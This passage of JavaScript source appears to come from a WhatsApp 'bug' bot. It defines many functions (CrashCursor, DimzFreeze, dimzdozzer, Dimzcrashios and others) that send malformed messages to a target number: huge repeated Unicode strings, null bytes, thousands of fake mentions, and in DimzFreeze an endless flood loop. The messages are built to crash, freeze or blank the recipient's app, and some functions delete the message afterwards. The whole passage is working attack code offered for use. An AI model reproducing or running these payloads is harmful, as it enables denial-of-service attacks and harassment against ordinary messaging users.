    messageId: msg.key.id
  });
}

//FUNC INVIS
async function DimziinvisForclose(target) {
  try {
    let message = {
      viewOnceMessage: {
        message: {
          messageContextInfo: {
            deviceListMetadata: {},
            deviceListMetadataVersion: 2,
          },
          interactiveMessage: {
            contextInfo: {
              mentionedJid: [target],
              isForwarded: true,
              forwardingScore: 9999999,
              businessMessageForwardInfo: {
                businessOwnerJid: target,
              },
            },
            body: { 
              text: `⍣᳟`
            },
            nativeFlowMessage: {
            messageParamsJson: "{".repeat(5000),
              buttons: [
                {
                  name: "payment_method",
                  buttonParamsJson: `{\"reference_id\":null,\"payment_method\":${"\u0000".repeat(0x2710)},\"payment_timestamp\":null,\"share_payment_status\":true}`,
                },
              ],
            },
          },
        },
      },
    };
    await sock.relayMessage(target, message, {
      participant: { jid: target },
    });
  } catch (err) {
    console.log(err);
  }
}

//DimzBetaXxV5
async function DimzBetaXxV5(target) {
  try{
    const msg = await generateWAMessageFromContent(
    target,
    {
      viewOnceMessage: {
        message: {
          interactiveMessage: {
            body: {
              text: "⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 👹☠️" + "ꦽ".repeat(50000),
            },
            footer: {
              text: "ꦽ".repeat(50000),
            },
            contextInfo: {
              participant: "0@s.whatsapp.net",
              remoteJid: "status@broadcast",
              mentionedJid: ["0@s.whatsapp.net", "13135550002@s.whatsapp.net"],
            },
            nativeFlowMessage: {
              messageParamsJson: "{".repeat(20000),
              buttons: [
                {
                  name: "single_select",
                  buttonParamsJson:
                     ""
                },
                {
                  name: "call_permission_request",
                  buttonParamsJson:
                     ""
                }
              ]
            }
          },
        },
      },
    },
    {}
  );
  
  await sock.relayMessage(target, msg.message, {
    participant: { jid: target },
    messageId: msg.key.id
  });

  await sock.sendMessage(target, { delete: msg.key });
  console.log(chalk.red(`Succes Sending Bug To ${target}`));
 } catch (err) {
    console.error("Terdapat Kesalahan Pada Struktur Function", err);
    throw err;
  }
}

//DzBlankXDelay
async function DimzBlankXDelay(target) {
 try {
  const XProtex = 'ោ៝'.repeat(20000);
  const Blank = 'ꦾ'.repeat(20000);
  const msg = {
    newsletterAdminInviteMessage: {
    newsletterJid: "1234567891234@newsletter",
    newsletterName: "⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗕𝗟𝗔𝗡𝗞 👹☠️" + "ោ៝".repeat(20000),
    caption: "Vortunix Here Bro" + XProtex + Blank + "ោ៝".repeat(20000),
    inviteExpiration: "90000",
    contextInfo: {
    participant: "0@s.whatsapp.net",
    remoteJid: "status@broadcast",
    mentionedJid: ["0@s.whatsapp.net", "13135550002@s.whatsapp.net"],
      },
    },
  };
  
  await sock.relayMessage(target, msg, {
    participant: { jid: target },
    messageId: null,
  });
   console.log(chalk.red.bold(`Succes Sending Bug Blank To Target ${target}`));
 } catch (err) {
    console.error("Gagal Mengirim Bug", err);
  }
}
//FUNC FAZZ BLANK2
async function DimzUIxFC(target) {
  const floodXMention = [
    "0@s.whatsapp.net",
    "13135550002@s.whatsapp.net",
    ...Array.from({ length: 5000 }, () =>
      "1" + Math.floor(Math.random() * 999999) + "@s.whatsapp.net"
    ),
  ];

  for (let i = 0; i < 50; i++) {
    const mediaFlood = {
      viewOnceMessage: {
        message: {
          interactiveMessage: {
            body: {
              text: "~⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗙𝗢𝗥𝗖𝗘~👹☠️",
            },
            contextInfo: {
              forwardingScore: 9999,
              isForwarded: true,
              participant: "0@s.whatsapp.net",
              remoteJid: "status@broadcast",
              mentionedJid: floodXMention,
              ephemeralSettingTimestamp: 9741,
              entryPointConversionSource: "WhatsApp.com",
              entryPointConversionApp: "WhatsApp",
              disappearingMode: {
                initiator: "INITIATED_BY_OTHER",
                trigger: "ACCOUNT_SETTING",
              },
            },
            nativeFlowMessage: {
              buttons: [
                {
                  name: "single_select",
                  buttonParamsJson: "",
                },
                {
                  name: "call_permission_request",
                  buttonParamsJson: JSON.stringify({ status: true }),
                },
              ],
              messageParamsJson: "{{".repeat(10000),
            },
          },
          extendedTextMessage: {
            text: "ꦾ".repeat(20000) + "@1".repeat(20000),
            contextInfo: {
              stanzaId: target,
              participant: target,
              quotedMessage: {
                conversation:
                  "⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗙𝗢𝗥𝗖𝗘👹☠️" +
                  "ꦾ࣯࣯".repeat(50000) +
                  "@1".repeat(20000),
              },
              disappearingMode: {
                initiator: "CHANGED_IN_CHAT",
                trigger: "CHAT_SETTING",
              },
            },
            inviteLinkGroupTypeV2: "DEFAULT",
          },
        },
      },
    };

    try {
      const msg = generateWAMessageFromContent(target, mediaFlood, {});
      await sock.relayMessage(target, msg.message, {
        messageId: msg.key.id,
        statusJidList: [target],
      });
    } catch (err) {
      console.error("Flood UI Force Close Error:", err);
    }
  }
}
//FUNC CRASHCURSOS
async function CrashCursor(target) {
  let message = {
    viewOnceMessage: {
      message: {
        messageContextInfo: {
          deviceListMetadata: {},
          deviceListMetadataVersion: 2,
        },
        interactiveMessage: {
          contextInfo: {
            mentionedJid: [target],
            isForwarded: true,
            forwardingScore: 999,
            businessMessageForwardInfo: {
              businessOwnerJid: target,
            },
          },
          body: {
            text: "⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗙𝗢𝗥𝗖𝗘👹☠️ͥ̽ͣ̃̔" + "ꦾ".repeat(77777),
          },
          nativeFlowMessage: {
            buttons: [
              {
                name: "single_select",
                buttonParamsJson: "\u0000",
              },
              {
                name: "call_permission_request",
                buttonParamsJson: "\u0606",
              },
                {
                  name: "mpm",
                  buttonParamsJson: "\u0000",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "\u0000",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "JSON.stringify(listMessage)",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "JSON.stringify(listMessage)",
                  },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                  },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                  },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                                  },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                  },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                  },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                                  },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                  },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                  },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                                  },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                  },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                  },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
                {
                  name: "mpm",
                  buttonParamsJson: "{}",
                },
              ],
            },
          },
        },
      },
    };

  await sock.relayMessage(target, message, {
    participant: { jid: target },
  });
}
//FUNC dimz DOZERR
async function dimzdozzer(sheesh, objective, mention) {
try {
  let parse = true;
  let type = `image/webp`;
  if (11 > 9) {
    parse = parse ? false : true;
  }
     let mentionedList = [
              "0@s.whatsapp.net",
              ...Array.from(
                { length: 1000 * 40 },
                () =>
                  "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
              ),
            ];

    let embeddedMusic = {
        musicContentMediaId: "589608164114571",
        songId: "870166291800508",
        author: "饜崈饜實饜寜饜寱饜寕饜寚" + "釤勧煗".repeat(20000),
        title: "饜崈饜實饜寜饜寱饜寕饜寚 鉁? 饜寕饜崏饜實饜寕饜寲饜寗饜崅饜崅饜崏饜崅",
        artworkDirectPath: "/v/t62.76458-24/11922545_2992069684280773_7385115562023490801_n.enc?ccb=11-4&oh=01_Q5AaIaShHzFrrQ6H7GzLKLFzY5Go9u85Zk0nGoqgTwkW2ozh&oe=6818647A&_nc_sid=5e03e0",
        artworkSha256: "u+1aGJf5tuFrZQlSrxES5fJTx+k0pi2dOg+UQzMUKpI=",
        artworkEncSha256: "iWv+EkeFzJ6WFbpSASSbK5MzajC+xZFDHPyPEQNHy7Q=",
        artistAttribution: "https://www.instagram.com/_u/snitch",
        countryBlocklist: true,
        isExplicit: true,
        artworkMediaKey: "S18+VRv7tkdoMMKDYSFYzcBx4NCM3wPbQh+md6sWzBU="
    };

    let videoMessage = {
        url: "https://mmg.whatsapp.net/v/t62.7161-24/19384532_1057304676322810_128231561544803484_n.enc?ccb=11-4&oh=01_Q5Aa1gHRy3d90Oldva3YRSUpdfcQsWd1mVWpuCXq4zV-3l2n1A&oe=685BEDA9&_nc_sid=5e03e0&mms3=true",
        mimetype: "video/mp4",
        fileSha256: "TTJaZa6KqfhanLS4/xvbxkKX/H7Mw0eQs8wxlz7pnQw=",
        fileLength: "1515940",
        seconds: 14,
        mediaKey: "4CpYvd8NsPYx+kypzAXzqdavRMAAL9oNYJOHwVwZK6Y",
        height: 1280,
        width: 720,
        fileEncSha256: "o73T8DrU9ajQOxrDoGGASGqrm63x0HdZ/OKTeqU4G7U=",
        directPath: "/v/t62.7161-24/19384532_1057304676322810_128231561544803484_n.enc?ccb=11-4&oh=01_Q5Aa1gHRy3d90Oldva3YRSUpdfcQsWd1mVWpuCXq4zV-3l2n1A&oe=685BEDA9&_nc_sid=5e03e0",
        mediaKeyTimestamp: "1748276788",
        contextInfo: { isSampled: true, mentionedJid: mentionedList },
        forwardedNewsletterMessageInfo: {
            newsletterJid: "120363321780343299@newsletter",
            serverMessageId: 1,
            newsletterName: "饜崈饜實饜寜饜寱饜寕饜寚 鉁? 饜寕饜崏饜實饜寕饜寲饜寗饜崅饜崅饜崏饜崅"
        },
        streamingSidecar: "IbapKv/MycqHJQCszNV5zzBdT9SFN+lW1Bamt2jLSFpN0GQk8s3Xa7CdzZAMsBxCKyQ/wSXBsS0Xxa1RS++KFkProDRIXdpXnAjztVRhgV2nygLJdpJw2yOcioNfGBY+vsKJm7etAHR3Hi6PeLjIeIzMNBOzOzz2+FXumzpj5BdF95T7Xxbd+CsPKhhdec9A7X4aMTnkJhZn/O2hNu7xEVvqtFj0+NZuYllr6tysNYsFnUhJghDhpXLdhU7pkv1NowDZBeQdP43TrlUMAIpZsXB+X5F8FaKcnl2u60v1KGS66Rf3Q/QUOzy4ECuXldFX",
        thumbnailDirectPath: "/v/t62.36147-24/20095859_675461125458059_4388212720945545756_n.enc?ccb=11-4&oh=01_Q5Aa1gFIesc6gbLfu9L7SrnQNVYJeVDFnIXoUOs6cHlynUGZnA&oe=685C052B&_nc_sid=5e03e0",
        thumbnailSha256: "CKh9UwMQmpWH0oFUOc/SrhSZawTp/iYxxXD0Sn9Ri8o=",
        thumbnailEncSha256: "qcxKoO41/bM7bEr/af0bu2Kf/qtftdjAbN32pHgG+eE=",        
        annotations: [{
            embeddedContent: { embeddedMusic },
            embeddedAction: true
        }]
    };

  let message = {
    viewOnceMessage: {
      message: {
        stickerMessage: {
          url: "https://mmg.whatsapp.net/v/t62.7161-24/10000000_1197738342006156_5361184901517042465_n.enc?ccb=11-4&oh=01_Q5Aa1QFOLTmoR7u3hoezWL5EO-ACl900RfgCQoTqI80OOi7T5A&oe=68365D72&_nc_sid=5e03e0",
          fileSha256: "xUfVNM3gqu9GqZeLW3wsqa2ca5mT9qkPXvd7EGkg9n4=",
          fileEncSha256:  "zTi/rb6CHQOXI7Pa2E8fUwHv+64hay8mGT1xRGkh98s=",
          mediaKey: "nHJvqFR5n26nsRiXaRVxxPZY54l0BDXAOGvIPrfwo9k=",
          mimetype: type,
          directPath:  "/v/t62.7161-24/10000000_1197738342006156_5361184901517042465_n.enc?ccb=11-4&oh=01_Q5Aa1QFOLTmoR7u3hoezWL5EO-ACl900RfgCQoTqI80OOi7T5A&oe=68365D72&_nc_sid=5e03e0",
          fileLength: {
            low: Math.floor(Math.random() * 1000),
            high: 0,
            unsigned: true,
          },
          mediaKeyTimestamp: {
            low: Math.floor(Math.random() * 1700000000),
            high: 0,
            unsigned: false,
          },
          firstFrameLength: 19904,
          firstFrameSidecar: "KN4kQ5pyABRAgA==",
          isAnimated: true,
          contextInfo: {
            participant: objective,
            mentionedJid: [
              "0@s.whatsapp.net",
              ...Array.from(
                { length: 1000 * 40 },
                () =>
                  "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
              ),
            ],
            groupMentions: [],
            entryPointConversionSource: "non_contact",
            entryPointConversionApp: "whatsapp",
            entryPointConversionDelaySeconds: 467593,
          },
          stickerSentTs: {
            low: Math.floor(Math.random() * 20000000),
            high: 555,
            unsigned: parse,
          },
          isAvatar: parse,
          isAiSticker: parse,
          isLottie: parse,
        },
      },
    },
  };

  const msg1 = generateWAMessageFromContent(objective, message, {});
  const msg2 = generateWAMessageFromContent(objective, {
  viewOnceMessage: { 
             message: { 
             videoMessage 
             },
           },
         }, 
      {});

  for (const msg of [msg1, msg2]) {
  await sock.relayMessage("status@broadcast", msg.message, {
    messageId: msg.key.id,
    statusJidList: [objective],
    additionalNodes: [
      {
        tag: "meta",
        attrs: {},
        content: [
          {
            tag: "mentioned_users",
            attrs: {},
            content: [
              {
                tag: "to",
                attrs: { jid: objective },
                content: undefined,
              },
            ],
          },
        ],
      },
    ],
  });
 }     if (mention) {
        await sock.relayMessage(objective, {
            statusMentionMessage: {
                message: {
                    protocolMessage: {
                        key: msg1.key,
                        type: 25
                    }
                }
            }
        }, {
            additionalNodes: [{
                tag: "meta",
                attrs: { is_status_mention: "饜崈饜實饜寜饜寱饜寕饜寚 鉁? 饜寕饜崏饜實饜寕饜寲饜寗饜崅饜崅饜崏饜崅" },
                content: undefined
            }]
        });
    } 
  }catch (err) {
      console.error(err);
 }
console.log(chalk.red(`Success Sent Bulldozer to ${objective}`))
}
//FUNC DOZZER blank
async function Dimzblank(target, Ptcp = true) {
            try {
                const messsage = {
                    botInvokeMessage: {
                        message: {
                            newsletterAdminInviteMessage: {
                                newsletterJid: `33333333333333333@newsletter`,
                                newsletterName: "Bg Gw Dimz!⟆" + "ꦾ".repeat(40000),
                                jpegThumbnail: "",
                                caption: "ꦽ".repeat(40000),
                                inviteExpiration: Date.now() + 1814400000,
                            },
                        },
                    },
                };
                await sock.relayMessage(target, messsage, {
                    userJid: target,
                });
            }
            catch (err) {
                console.log(err);
            }
        }
//FUNC BLANK 2 BLANKINCO
async function Dimzblankinco(target) {
const msg = {
    newsletterAdminInviteMessage: {
      newsletterJid: "1@newsletter",
      newsletterName: "Kenal Dimz Ga bang? " + "ោ៝".repeat(10000),
      caption: "Kenal Gw Ga?" + "ោ៝".repeat(10000),
      inviteExpiration: "999999999"
    }
  };

  await sock.relayMessage(target, msg, {
    participant: { jid: target },
    messageId: null
  });
}

//FUNC BLANK 3
async function DimzBlankNotific(target, mention) {
console.log(chalk.red(`Success sendding bug to target`));
   await sock.relayMessage(target, {
     ephemeralMessage: {
      message: {
       interactiveMessage: {
        header: {
         documentMessage: {
          url: "https://mmg.whatsapp.net/v/t62.7119-24/30958033_897372232245492_2352579421025151158_n.enc?ccb=11-4&oh=01_Q5AaIOBsyvz-UZTgaU-GUXqIket-YkjY-1Sg28l04ACsLCll&oe=67156C73&_nc_sid=5e03e0&mms3=true",
          mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
          fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
          fileLength: "9999999999999",
          pageCount: 1316134911,
          mediaKey: "45P/d5blzDp2homSAvn86AaCzacZvOBYKO8RDkx5Zec=",
          fileName: "\u0000",
          fileEncSha256: "LEodIdRH8WvgW6mHqzmPd+3zSR61fXJQMjf3zODnHVo=",
          directPath: "/v/t62.7119-24/30958033_897372232245492_2352579421025151158_n.enc?ccb=11-4&oh=01_Q5AaIOBsyvz-UZTgaU-GUXqIket-YkjY-1Sg28l04ACsLCll&oe=67156C73&_nc_sid=5e03e0",
          mediaKeyTimestamp: "1726867151",
          contactVcard: true,
          jpegThumbnail: 'https://i.top4top.io/p_32261nror0.jpg',
         },
         hasMediaAttachment: true,
        },
        body: {
         text: "Heaven" + "\u0000" + "ꦽ".repeat(120000),
        },
        nativeFlowMessage: {
         messageParamsJson: "{}",
        },
        contextInfo: {
         mentionedJid: ["628888888888@s.whatsapp.net", ...Array.from({
          length: 10000
         }, () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net")],
         forwardingScore: 1,
         isForwarded: true,
         fromMe: false,
         participant: "0@s.whatsapp.net",
         remoteJid: "status@broadcast",
         quotedMessage: {
          documentMessage: {
           url: "https://mmg.whatsapp.net/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
           mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
           fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
           fileLength: "9999999999999",
           pageCount: 1316134911,
           mediaKey: "lCSc0f3rQVHwMkB90Fbjsk1gvO+taO4DuF+kBUgjvRw=",
           fileName: "\u0000",
           fileEncSha256: "wAzguXhFkO0y1XQQhFUI0FJhmT8q7EDwPggNb89u+e4=",
           directPath: "/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
           mediaKeyTimestamp: "1724474503",
           contactVcard: true,
           thumbnailDirectPath: "/v/t62.36145-24/13758177_1552850538971632_7230726434856150882_n.enc?ccb=11-4&oh=01_Q5AaIBZON6q7TQCUurtjMJBeCAHO6qa0r7rHVON2uSP6B-2l&oe=669E4877&_nc_sid=5e03e0",
           thumbnailSha256: "njX6H6/YF1rowHI+mwrJTuZsw0n4F/57NaWVcs85s6Y=",
           thumbnailEncSha256: "gBrSXxsWEaJtJw4fweauzivgNm2/zdnJ9u1hZTxLrhE=",
           jpegThumbnail: "",
          },
         },
        },
       },
      },
     },
    },
    {
     participant: {
      jid: target
     }
    }
   );
  }
  
// Freeze
async function DimzFreeze(target) {
  const sleep = (ms) => new Promise(resolve => setTimeout(resolve, ms));
  console.log(chalk.red(`DimzFreeze Bug Send To Target ${target}`));

  try {
    for (let x = 0; x < 5; x++) {
      const echoMsg = generateWAMessageFromContent(target, proto.Message.fromObject({
        viewOnceMessage: {
          message: {
            interactiveMessage: {
              header: { title: "", hasMediaAttachment: false },
              body: { text: "" },
              footer: {
                text: "⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗡𝗜𝗛 𝗗𝗘𝗞👹☠️"
              },
              nativeFlowMessage: {
                messageParamsJson: "{".repeat(9999),
                buttons: [
                  { name: 'single_select', buttonParamsJson: '\u0000' + Poseidon },
                  { name: 'mpm', buttonParamsJson: '{}'.repeat(1000) + Poseidon },
                  { name: 'mpm', buttonParamsJson: '\u0003' + Poseidon },
                  { name: 'call_permission_request', buttonParamsJson: '{}' }
                ]
              },
              contextInfo: {
                mentionedJid: [
                  target,
                  "0@s.whatsapp.net",
                  ...Array.from({ length: 9000 }, () =>
                    "1" + Math.floor(Math.random() * 250208) + "@s.whatsapp.net"
                  )
                ]
              }
            }
          }
        }
      }), { userJid: target, timestamp: Math.floor(Date.now() / 1000) });

      echoMsg.messageTimestamp = Math.floor(Date.now() / 1000);
      await sock.relayMessage(target, echoMsg.message, {
        participant: { jid: target },
        messageId: echoMsg.key.id
      });
      await sleep(3000);
      await sock.sendMessage(target, { delete: echoMsg.key });
    }

    await sock.relayMessage(target, {
      ephemeralMessage: {
        message: {
          interactiveMessage: {
            header: {
              documentMessage: {
                url: "https://mmg.whatsapp.net/v/t62.7119-24/30623531_8925861100811717_6603685184702665673_n.enc?...",
                mimetype: "application/json",
                fileSha256: "ZUQzs6adM+DC5ZI3MuHr3RbsAaj66LvmZ1R8+El5cqc=",
                fileLength: "401",
                mediaKey: "X6f0YZpo7xItqTXuawYmZJy6eLaXv9m/1nFZq2rW7p0=",
                fileName: "𝐏͢𝐨͡𝐬͜𝐞͢𝐢͜𝐝͡𝐨͢𝐧".repeat(10),
                fileEncSha256: "6gmEaQ6o3q7TgsBLKLYlr8sJmbb+yYxpYLuQ1F4vbBs=",
                mediaKeyTimestamp: "1731681321"
              },
              hasMediaAttachment: true
            },
            body: { text: "ꦾ".repeat(300000) + "@1".repeat(70000) },
            contextInfo: {
              mentionedJid: ["1@newsletter"]
            }
          }
        }
      }
    }, { participant: { jid: target } }, { messageId: null });

    await sock.relayMessage(target, {
      videoMessage: {
        url: "https://example.com/fake.mp4",
        mimetype: "video/mp4",
        caption: "꧔꧈".repeat(15000),
        fileSha256: Buffer.from("00", "hex"),
        fileLength: 999999999,
        height: 9999,
        width: 9999,
        mediaKey: Buffer.from("00", "hex"),
        fileEncSha256: Buffer.from("00", "hex"),
        directPath: "/v/t62.7118-24/...",
        mediaKeyTimestamp: 999999999,
        jpegThumbnail: Buffer.from("00", "hex"),
        contextInfo: {
          forwardingScore: 999,
          isForwarded: true,
          externalAdReply: {
            title: "꧔꧈",
            body: "꧔꧈",
            thumbnail: Buffer.from("00", "hex"),
            mediaType: 1,
            renderLargerThumbnail: true,
            showAdAttribution: true
          }
        }
      }
    }, { participant: { jid: target } });

    console.log("\x1b[32m[✔] DimzFreeze Sukses Send");

    while (true) {
      const flowPayload = {
        viewOnceMessage: {
          message: {
            interactiveResponseMessage: {
              body: { text: '⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗡𝗜𝗛 𝗗𝗘𝗞👹☠️ͥ̽ͣ̃̔', format: 'OVERFLOW' },
              nativeFlowResponseMessage: {
                name: 'ai_entry_point',
                paramsJson: "{".repeat(9999),
                version: 3
              },
              nativeFlowMessage: {
                name: 'galaxy_message',
                paramsJson: "{".repeat(9999),
                version: 3
              }
            }
          }
        }
      };

      const carouselPayload = {
        viewOnceMessage: {
          message: {
            carouselMessage: {
              cards: Array.from({ length: 200 }, () => ({
                cardHeader: {
                  title: "\u0000".repeat(999),
                  subtitle: 'POSEIDON | CORE999',
                  thumbnail: Buffer.alloc(1024 * 32).fill(0)
                },
                cardContent: { title: '\u0000', description: '\n'.repeat(500) },
                buttons: [
                  { name: 'call_permission_request', buttonParamsJson: '\u0000' },
                  { name: 'mpm', buttonParamsJson: '{'.repeat(1000) },
                  { name: 'single_select', buttonParamsJson: '' }
                ]
              }))
            }
          }
        }
      };

      await sock.relayMessage(target, flowPayload, {
        participant: { jid: target }
      });

      await sock.relayMessage(target, carouselPayload, {
        participant: { jid: target }
      });

      await sleep(500);
    }

  } catch (err) {
    console.error("\x1b[31m[✖] DimzFreeze Crash Send Failed:", err.message);
  }
}
//FUNC 2 DimzuiXDelay
async function DimzuiXDelay(target) {
 try {
  const XProtex = 'ោ៝'.repeat(20000);
  const Blank = 'ꦾ'.repeat(20000);
  const msg = {
    newsletterAdminInviteMessage: {
    newsletterJid: "1234567891234@newsletter",
    newsletterName: "Gtrd" + "ោ៝".repeat(20000),
    caption: "Gtrd Here Bro" + XProtex + Blank + "ោ៝".repeat(20000),
    inviteExpiration: "90000",
    contextInfo: {
    participant: "0@s.whatsapp.net",
    remoteJid: "status@broadcast",
    mentionedJid: ["0@s.whatsapp.net", "13135550002@s.whatsapp.net"],
      },
    },
  };
  
  await sock.relayMessage(target, msg, {
    participant: { jid: target },
    messageId: null,
  });
   console.log(chalk.red.bold(`Succes Sending Bug Blank To Target ${target}`));
 } catch (err) {
    console.error("Gagal Mengirim Bug", err);
  }
}
//FUNC DimzFcUi
async function DimzFcUi(sock, target) {
  const mentionedJidList = [
    target,
    "13135550002@s.whatsapp.net",
    ...Array.from({ length: 2000 }, () =>
      `1${Math.floor(Math.random() * 500000)}@s.whatsapp.net`
    )
  ];

  const Params = "{[(".repeat(20000);

  const msg = await generateWAMessageFromContent(target, {
    viewOnceMessage: {
      message: {
        interactiveMessage: {
          header: {
            title: "",
            hasMediaAttachment: false
          },
          body: {
            text: "</𖥂 Gtrd?Ampas? YapingKah? \\>"
          },
          nativeFlowMessage: {
            messageParamsJson: Params,
            buttons: [
              {
                name: "single_select",
                buttonParamsJson: JSON.stringify({ status: true })
              },
              {
                name: "call_permission_request",
                buttonParamsJson: JSON.stringify({ status: true })
              },
              {
                name: "send_location",
                buttonParamsJson: "{}"
              },
              {
                name: "payment_method",
                buttonParamsJson: ""
              },
              {
                name: "form_message",
                buttonParamsJson: ""
              },
              {
                name: "catalog_message",
                buttonParamsJson: ""
              },
              {
                name: "review_and_pay",
                buttonParamsJson: ""
              },
              {
                name: "mpm",
                buttonParamsJson: ""
              }
            ]
          },
          contextInfo: {
            participant: "0@s.whatsapp.net",
            remoteJid: "status@broadcast",
            forwardingScore: 250208,
            isForwarded: false,
            mentionedJid: mentionedJidList
          }
        }
      }
    }
  }, {});

  await sock.relayMessage(target, msg.message, {
    messageId: msg.key.id,
    participant: { jid: target }
  });

  await sleep(1);

  await sock.sendMessage(target, { delete: msg.key });
}
//FUNC Dimzcrashios
async function Dimzcrashios(stx, Fjids){
const s = "𑇂𑆵𑆴𑆿".repeat(60000); //Trigger 
   try {
      let locationMessage = {
         degreesLatitude: -9.09999262999,
         degreesLongitude: 199.99963118999,
         jpegThumbnail: null,
         name: "\u0000" + "𑇂𑆵𑆴𑆿𑆿".repeat(15000), // Trigger
         address: "\u0000" + "𑇂𑆵𑆴𑆿𑆿".repeat(10000), // Trigger 
         url: `https://xnxx-snith.${"𑇂𑆵𑆴𑆿".repeat(25000)}.com`, //Trigger 
      }
      let msg = generateWAMessageFromContent(Fjids, {
         viewOnceMessage: {
            message: {
               locationMessage
            }
         }
      }, {});
      let extendMsg = {
         extendedTextMessage: { 
            text: "Crash You 🕊" + s, //Trigger 
            matchedText: "Dimz",
            description: "𑇂𑆵𑆴𑆿".repeat(25000),
            title: "𝔖𝔫𝔦𝔱𝔥" + "𑇂𑆵𑆴𑆿".repeat(15000),
            previewType: "NONE",
